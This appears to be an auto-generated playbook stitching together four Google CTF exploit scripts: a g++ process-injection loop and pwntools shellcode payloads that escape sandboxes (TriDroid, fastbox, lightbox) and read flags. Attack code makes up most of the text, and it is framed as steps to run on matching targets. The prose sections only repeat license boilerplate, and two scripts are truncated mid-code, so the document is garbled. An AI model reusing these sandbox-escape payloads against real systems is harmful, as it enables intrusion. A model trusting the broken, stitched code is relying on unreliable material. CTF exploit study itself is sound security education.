# exploit

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-292B7BE2CD10E557`
> Repository: google/google-ctf
> Original path: 2019/quals/sandbox-devmaster-8001/src/exploit/exploit.sh
> Source: https://github.com/google/google-ctf/blob/3aae686bc6fc976304c7d50b9c3b6b6ada3613a7/2019/quals/sandbox-devmaster-8001/src/exploit/exploit.sh
> License: Apache-2.0
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** 2019
**Difficulty:** 

## Description

!/bin/bash Copyright 2019 Google LLC  Licensed under the Apache License, Version 2.0 (the "License"); you may not use this file except in compliance with the License. You may obtain a copy of the License at  http:#www.apache.org/licenses/LICENSE-2.0  Unless required by applicable law or agreed to in writing, software distributed under the License is distributed on an "AS IS" BASIS, WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied. See the License for the specific language governing permissions and limitations under the License. Author: Ian Eldred Pudney Try injecting up to 10 times to avoid race conditions

## Concept

!/bin/bash Copyright 2019 Google LLC  Licensed under the Apache License, Version 2.0 (the "License"); you may not use this file except in compliance with the License. You may obtain a copy of the License at  http:#www.apache.org/licenses/LICENSE-2.0  Unless required by applicable law or agreed to in writing, software distributed under the License is distributed on an "AS IS" BASIS, WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied. See the License for the specific language governing permissions and limitations under the License. Author: Ian Eldred Pudney Try injecting up to 10 times to avoid race conditions

## Objective

Use the documented exploit script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- exploit
- binary_exploitation
- Express
- Apache
- Python
- Java
- Node.js

## Tools

file, python, pwntools, gdb

## Phases

### analysis: Review the documented script

!/bin/bash Copyright 2019 Google LLC  Licensed under the Apache License, Version 2.0 (the "License"); you may not use this file except in compliance with the License. You may obtain a copy of the License at  http:#www.apache.org/licenses/LICENSE-2.0  Unless required by applicable law or agreed to in writing, software distributed under the License is distributed on an "AS IS" BASIS, WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied. See the License for the specific language governing permissions and limitations under the License. Author: Ian Eldred Pudney Try injecting up to 10 times to avoid race conditions

**Expected:** The script's inputs and assumptions match the target.

### exploitation: exploit

Run the documented exploit script with challenge-specific values.

```bash
#!/bin/bash

# Copyright 2019 Google LLC
#
# Licensed under the Apache License, Version 2.0 (the "License");
# you may not use this file except in compliance with the License.
# You may obtain a copy of the License at
#
#      http:#www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing, software
# distributed under the License is distributed on an "AS IS" BASIS,
# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
# See the License for the specific language governing permissions and
# limitations under the License.

# Author: Ian Eldred Pudney

gpp_process=""
while [ -z "$gpp_process" ]; do
  gpp_process="$(pgrep -u sandbox-runner-1 g++ | head -1)"
done
echo "Injecting into process: $gpp_process"

# Try injecting up to 10 times to avoid race conditions

./injector $gpp_process "main_hacked"
if [ $? -eq 0 ]; then
  echo "Injection result: 0"
  exit 0
fi

./injector $gpp_process "main_hacked"
if [ $? -eq 0 ]; then
  echo "Injection result: 0"
  exit 0
fi

./injector $gpp_process "main_hacked"
if [ $? -eq 0 ]; then
  echo "Injection result: 0"
  exit 0
fi

./injector $gpp_process "main_hacked"
if [ $? -eq 0 ]; then
  echo "Injection result: 0"
  exit 0
fi

./injector $gpp_process "main_hacked"
if [ $? -eq 0 ]; then
  echo "Injection result: 0"
  exit 0
fi

./injector $gpp_process "main_hacked"
if [ $? -eq 0 ]; then
  echo "Injection result: 0"
  exit 0
fi

./injector $gpp_process "main_hacked"
if [ $? -eq 0 ]; then
  echo "Injection result: 0"
  exit 0
fi

./injector $gpp_process "main_hacked"
if [ $? -eq 0 ]; then
  echo "Injection result: 0"
  exit 0
fi

./injector $gpp_process "main_hacked"
if [ $? -eq 0 ]; then
  echo "Injection result: 0"
  exit 0
fi

./injector $gpp_process "main_hacked"
if [ $? -eq 0 ]; then
  echo "Injection result: 0"
  exit 0
fi

echo "Injection result: 1"
```

**Expected:** The script produces the documented output or exploit result.

### analysis: Review the documented script

!/usr/bin/env python3 Copyright 2021 Google LLC  Licensed under the Apache License, Version 2.0 (the "License"); you may not use this file except in compliance with the License. You may obtain a copy of the License at  https://www.apache.org/licenses/LICENSE-2.0  Unless required by applicable law or agreed to in writing, software distributed under the License is distributed on an "AS IS" BASIS, WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied. See the License for the specific language governing permissions and limitations under the License.  Author: Sajjad "JJ" Arshad (sajjadium)

**Expected:** The script's inputs and assumptions match the target.

### exploitation: exploit

Run the documented exploit script with challenge-specific values.

```python
#!/usr/bin/env python3
# Copyright 2021 Google LLC
#
# Licensed under the Apache License, Version 2.0 (the "License");
# you may not use this file except in compliance with the License.
# You may obtain a copy of the License at
#
#    https://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing, software
# distributed under the License is distributed on an "AS IS" BASIS,
# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
# See the License for the specific language governing permissions and
# limitations under the License.
#
# Author: Sajjad "JJ" Arshad (sajjadium)

import base64
import subprocess
from pwn import *
import sys
import argparse

parser = argparse.ArgumentParser()
parser.add_argument('--host', action='store', help='Host IP/domain', required=True)
parser.add_argument('--port', action='store', type=int, help='Port number', required=True)
parser.add_argument('--pow', action='store_true', help='Handle proof of work', required=False)
args = parser.parse_args()

exploit_js = b"""
function pack(number) {
    let hexed = number.toString(16).padStart(16, 0);
    let rev_hexed = [];
    for (let i = hexed.length - 2; i >= 0; i -= 2) {
        rev_hexed.push(hexed.slice(i, i + 2));
    }
    return unhex(rev_hexed.join(''));
}

function unpack(bytes) {
    let hexed = hex(bytes);
    let rev_hexed = [];
    for (let i = hexed.length - 2; i >= 0; i -= 2) {
        rev_hexed.push(hexed.slice(i, i + 2));
    }
    return parseInt(rev_hexed.join(''), 16);
}

function hex(bytes) {
    let hexed = [];
    for (let i = 0; i " % base64.b64encode(exploit_js)).decode()

r = remote(args.host, args.port)

if args.pow:
  print(r.recvuntil("You can run the solver with:\n").decode())
  proof_of_work = r.recvuntil("Solution?").decode()
  print(proof_of_work)
  answer = subprocess.check_output(proof_of_work.strip().split("\n")[0], shell=True).decode().strip()
  print(answer)
  r.sendline(answer.split("\n")[-1])

print(r.recvuntil("Preparing TriDroid. This may take a while ...\n").decode())

print(r.recvuntil("Please enter your name encoded in base64:\n").decode())
r.sendline(final_exploit)

print(r.recvuntil("Thank you! Check out the logs. This may take a while ...\n").decode())

print(r.recvuntil("TriDroid: Flag: ").decode())
encrypted_flag = r.recvline().decode().strip()

subprocess.call("javac Exploit.java", shell=True)
print(subprocess.check_output("java Exploit " + encrypted_flag, shell=True).decode().strip())

r.interactive()
```

**Expected:** The script produces the documented output or exploit result.

### analysis: Review the documented script

!/usr/bin/env python3 -*- coding: utf-8 -*- Copyright 2023 Google LLC  Licensed under the Apache License, Version 2.0 (the "License"); you may not use this file except in compliance with the License. You may obtain a copy of the License at  https://www.apache.org/licenses/LICENSE-2.0  Unless required by applicable law or agreed to in writing, software distributed under the License is distributed on an "AS IS" BASIS, WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied. See the License for the specific language governing permissions and limitations under the License.

**Expected:** The script's inputs and assumptions match the target.

### exploitation: exploit

Run the documented exploit script with challenge-specific values.

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# Copyright 2023 Google LLC
#
# Licensed under the Apache License, Version 2.0 (the "License");
# you may not use this file except in compliance with the License.
# You may obtain a copy of the License at
#
#     https://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing, software
# distributed under the License is distributed on an "AS IS" BASIS,
# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
# See the License for the specific language governing permissions and
# limitations under the License.

import pwnlib.context
import pwnlib.tubes
import pwnlib.util
import pwnlib.util.misc
import pwnlib.shellcraft as sc
from pwnlib.util.packing import *
from pwnlib.asm import asm
from pwnlib.util.fiddling import hexdump

import sandboxed_api.sandbox2.forkserver_pb2 as forkserver_pb2

def handle_pow(r):
    print(r.recvuntil(b'python3 '))
    print(r.recvuntil(b' solve '))
    challenge = r.recvline().decode('ascii').strip()
    p = pwnlib.tubes.process.process(['kctf_bypass_pow', challenge])
    solution = p.readall().strip()
    r.sendline(solution)
    print(r.recvuntil(b'Correct\n'))

def send_payload(r, payload):
    r.sendline(str(len(payload)).encode('ascii'))
    r.send(payload)

pwnlib.context.context.arch = 'amd64'
pwnlib.context.context.bits = 64

def setup_connection(host, port):
    r = pwnlib.tubes.remote.remote(host, port)
    r.recvuntil(b'== proof-of-work: ')
    if r.recvline().startswith(b'enabled'):
        handle_pow(r)
    return r

debug = False

def DLOG(msg):
    if debug:
        print(msg)

def LOG(msg):
    print(msg)

def try_to_pwn(r):
    r.sendline(b'2')
    r.sendline(b'cool')
    fork_request = forkserver_pb2.ForkRequest()
    fork_request.mount_tree.node.root_node.writable = False
    fork_request.hostname = b'EGG' + b'A' * 20
    # for debugging
    add_info = 0
    prefix_len = 12 + fork_request.SerializeToString().index(b'EGG') + 11
    send_payload(r, asm(sc.linux.read(4, 'rsp', prefix_len + add_info) + 'push 0\nadd rax, 8\n' + sc.linux.write(1, 'rsp', 'rax') + sc.linux.echo(b'}}}}') + sc.linux.exit(0)))
    fork_request.hostname = b'a'
    fork_request.clone_flags = 0x20000000 | 0x10000000 | 0x20000
    fork_request.mode = forkserver_pb2.Mode.FORKSERVER_FORK
    fork_request.mount_tree.node.dir_node.outside = "/"
    fork_request_str = fork_request.SerializeToString()
    DLOG('[*] Fork request\n{}'.format(hexdump(fork_request_str)))
    sent_len = len(fork_request_str) + 4
    r.sendline(b'EGG' + p32(0x80000102) + p64(sent_len) + fork_request_str)
    read_flag = sc.open('flag', 0) + 'sub rsp, 100\n' + sc.read('rax', 'rsp', 100) + sc.write(1, 'rsp', 'rax')
    send_payload(r, asm(sc.linux.echo(b'Flag [[[[') + read_flag + sc.linux.echo(b']]]]') + sc.exit(0)))
    content = r.recvuntil([b'\0'*8, b'Flag [[[['])
    if not content.endswith(b'\0'*8):
        print('[-] lost prefix read race (reader stuck)')
        return None
    prefix_read = r.recvuntil(b'}}}}', drop=True)
    DLOG('[*] prefix read\n{}'.format(hexdump(prefix_read)))
    prefix_read = prefix_read[:prefix_len]
    valid = False
    if prefix_read.startswith(p32(0x80000102)) and prefix_read.endswith(b'EGG'):
        LOG('[+] read valid prefix (before to any forkserver read)')
        valid = True
    if prefix_read.endswith(b'EGG' + p32(0x80000102)):
        LOG('[+] read valid prefix (after forkserver "tag" read)')
        valid = True
    if not valid:
        LOG('[-] lost prefix read race (invalid read)')
        return None
    r.recvuntil(b'Flag [[[[')
    flag = r.recvuntil(b']]]]', drop=True, timeout=1)
    LOG('[*] Got flag: {}'.format(flag))
    return flag

def pwn(host, port, retries=10):
    for i in range(1, retries):
        print('>>> Attempt {}'.format(i))
        flag = try_to_pwn(setup_connection(host, port))
        if flag is not None:
            return flag
    return None

if __name__ == '__main__':
    import sys
    pwn(sys.argv[1], sys.argv[2])
    exit(0)
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: exploit

Run the documented exploit script with challenge-specific values.

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# Copyright 2023 Google LLC
#
# Licensed under the Apache License, Version 2.0 (the "License");
# you may not use this file except in compliance with the License.
# You may obtain a copy of the License at
#
#     https://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing, software
# distributed under the License is distributed on an "AS IS" BASIS,
# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
# See the License for the specific language governing permissions and
# limitations under the License.

import pwnlib.context
import pwnlib.tubes
import pwnlib.gdb
import pwnlib.util
import pwnlib.util.misc
import pwnlib.shellcraft as sc
from pwnlib.util.packing import *
from pwnlib.asm import asm
from pwnlib.util.fiddling import hexdump
import os

def handle_pow(r):
    print(r.recvuntil(b'python3 '))
    print(r.recvuntil(b' solve '))
    challenge = r.recvline().decode('ascii').strip()
    p = pwnlib.tubes.process.process(['kctf_bypass_pow', challenge])
    solution = p.readall().strip()
    r.sendline(solution)
    print(r.recvuntil(b'Correct\n'))

def send_payload(r, payload):
    r.sendline(str(len(payload)).encode('ascii'))
    r.send(payload)

pwnlib.context.context.arch = 'amd64'
pwnlib.context.context.bits = 64

def setup_connection(host, port):
#    r = pwnlib.tubes.process.process('../../challenge/chal')
    r = pwnlib.tubes.remote.remote(host, port)
#    r.recvuntil(b'== proof-of-work: ')
#    if r.recvline().startswith(b'enabled'):
#        handle_pow(r)
    return r

debug = False

def DLOG(msg):
    if debug:
        print(msg)

def LOG(msg):
    print(msg)

def rep(v, fd=1):
    return 'movq [rsp], ' + v + '\n' + sc.write(fd, 'rsp', 8)

def err(a, fd=1):
    return a + rep('rax', fd)

def check_err(r, msg):
   LOG('[*] ' + msg)
   err_code = u64(r.recv(8), sign='signed')
   if err_code >> Attempt {}'.format(i))
        try:
          flag = try_to_pwn(setup_connection(host, port))
          if flag:
              return flag
        except:
          pass
    return None

if __name__ == '__main__':
    import sys
    pwn(sys.argv[1], sys.argv[2])
    exit(0)
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `google/google-ctf`
- Path: `2019/quals/sandbox-devmaster-8001/src/exploit/exploit.sh`
- Commit: `3aae686bc6fc976304c7d50b9c3b6b6ada3613a7`
- URL: https://github.com/google/google-ctf/blob/3aae686bc6fc976304c7d50b9c3b6b6ada3613a7/2019/quals/sandbox-devmaster-8001/src/exploit/exploit.sh
- Source: https://github.com/google/google-ctf/blob/3aae686bc6fc976304c7d50b9c3b6b6ada3613a7/2021/quals/pwn-tridroid/challenge/exploit/exploit.py
- Source: https://github.com/google/google-ctf/blob/3aae686bc6fc976304c7d50b9c3b6b6ada3613a7/2023/quals/sandbox-fastbox/healthcheck/exploit/exploit.py
- Source: https://github.com/google/google-ctf/blob/3aae686bc6fc976304c7d50b9c3b6b6ada3613a7/2023/quals/sandbox-lightbox/healthcheck/exploit/exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
